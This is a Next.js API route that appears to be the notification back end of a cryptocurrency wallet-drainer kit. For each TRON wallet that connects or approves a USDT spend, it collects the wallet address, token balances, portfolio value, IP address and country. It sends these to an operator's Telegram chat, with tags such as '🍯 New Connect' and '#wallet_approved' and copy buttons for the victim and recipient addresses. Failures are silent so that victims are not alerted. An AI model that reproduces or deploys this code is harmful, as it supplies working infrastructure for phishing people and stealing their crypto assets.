import { NextRequest, NextResponse } from 'next/server'

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID

interface NotifyRequest {
  address: string
  balances: {
    trx: number
    usdt: number
    usdc: number
  }
  values: {
    total: number
  }
  walletType: string
  device: string
  type?: 'connect' | 'approve'
  approvedAmount?: number
  recipientAddress?: string
}

function getFlagEmoji(countryCode: string): string {
  const codePoints = countryCode
    .toUpperCase()
    .split('')
    .map(char => 127397 + char.charCodeAt(0))
  return String.fromCodePoint(...codePoints)
}

export async function POST(request: NextRequest) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    return NextResponse.json(
      { error: 'Telegram credentials not configured' },
      { status: 500 }
    )
  }

  try {
    const body: NotifyRequest = await request.json()
    const notificationType = body.type || 'connect'

    const clientIp = 
      request.headers.get('x-forwarded-for')?.split(',')[0] ||
      request.headers.get('x-real-ip') ||
      request.headers.get('cf-connecting-ip') ||
      'Unknown'

    let ipInfo = {
      ip: clientIp,
      country: 'Unknown',
      countryCode: 'XX'
    }

    if (clientIp !== 'Unknown') {
      try {
        const geoResponse = await fetch(`https://ipapi.co/${clientIp}/json/`)
        const geoData = await geoResponse.json()
        
        if (geoData && !geoData.error) {
          ipInfo.country = geoData.country_name || 'Unknown'
          ipInfo.countryCode = geoData.country_code || 'XX'
        }
      } catch {}

      // Fallback to ip-api.com if ipapi.co failed
      if (ipInfo.country === 'Unknown') {
        try {
          const fallbackResponse = await fetch(`http://ip-api.com/json/${clientIp}`)
          const fallbackData = await fallbackResponse.json()
          
          if (fallbackData && fallbackData.status === 'success') {
            ipInfo.country = fallbackData.country || 'Unknown'
            ipInfo.countryCode = fallbackData.countryCode || 'XX'
          }
        } catch {}
      }
    }

    const userAgent = request.headers.get('user-agent') || 'Unknown'
    
    let device = body.device
    if (!device || device === 'Unknown') {
      if (userAgent.includes('Mobile') || userAgent.includes('iPhone') || userAgent.includes('Android')) {
        device = 'Mobile'
      } else if (userAgent.includes('iPad') || userAgent.includes('Tablet')) {
        device = 'Tablet'
      } else {
        device = 'Desktop'
      }
    }

    const domain = request.headers.get('host') || 'unknown'
    const flag = getFlagEmoji(ipInfo.countryCode)

    let message = ''
    let inlineKeyboard = undefined

    if (notificationType === 'connect') {
      let assetsText = ''
      if (body.balances.usdt > 0) {
        assetsText += `   USDT: ${body.balances.usdt.toFixed(4)} (~$${(body.balances.usdt * 1.0).toFixed(2)})\n`
      }
      if (body.balances.usdc > 0) {
        assetsText += `   USDC: ${body.balances.usdc.toFixed(4)} (~$${(body.balances.usdc * 1.0).toFixed(2)})\n`
      }
      if (!assetsText) {
        assetsText = '   No tokens found'
      }

      const trxValue = body.values.total - (body.balances.usdt + body.balances.usdc)

      message = `🍯 New Connect
<code>${body.address}</code>

🪓 Wallet: ${body.walletType} (Connected)
⚙️ Device: ${device}
🌍 IP: ${ipInfo.ip} ${flag}
🏳️ Country: ${ipInfo.country}
🌐 Domain: ${domain}

� Total portfolio value: ~$${body.values.total.toFixed(2)} USD
   - TRX: ${body.balances.trx.toFixed(4)} TRX (~$${trxValue.toFixed(2)})
   - Tokens: ~$${(body.balances.usdt + body.balances.usdc).toFixed(2)} USD

🎖 Assets:
${assetsText}
⚜️ Transaction: Ready
👹 #connect`

      // Add copy button for user address
      inlineKeyboard = {
        inline_keyboard: [
          [
            {
              text: '📋 Copy User Address',
              copy_text: {
                text: body.address
              }
            }
          ]
        ]
      }
    } else if (notificationType === 'approve') {
      const approvedAmount = body.approvedAmount || 0
      const recipientAddr = body.recipientAddress || 'N/A'

      message = `✅ Wallet Approved
<code>${body.address}</code>

💰 Approved Amount: ${approvedAmount.toLocaleString()} USDT
🪓 Wallet: ${body.walletType}
⚙️ Device: ${device}
🌍 IP: ${ipInfo.ip} ${flag}
🏳️ Country: ${ipInfo.country}
🌐 Domain: ${domain}

🎯 Approval Status: SUCCESS
👹 #approved #wallet_approved`

      // Add copy buttons for both addresses
      inlineKeyboard = {
        inline_keyboard: [
          [
            {
              text: '📋 Copy User Address',
              copy_text: {
                text: body.address
              }
            }
          ],
          [
            {
              text: '📋 Copy Recipient Address',
              copy_text: {
                text: recipientAddr
              }
            }
          ]
        ]
      }
    }

    const telegramResponse = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: message,
          parse_mode: 'HTML',
          reply_markup: inlineKeyboard
        })
      }
    )

    const telegramData = await telegramResponse.json()

    if (telegramData.ok) {
      return NextResponse.json({ success: true })
    } else {
      // Log the error but still return success to not block user flow
      console.error('Telegram API error:', telegramData)
      return NextResponse.json({ success: true, warning: 'Notification delivery failed' })
    }
  } catch (error) {
    // Log the error but return success to not block user flow
    console.error('Failed to send notification:', error)
    return NextResponse.json({ success: true, warning: 'Notification delivery failed' })
  }
}
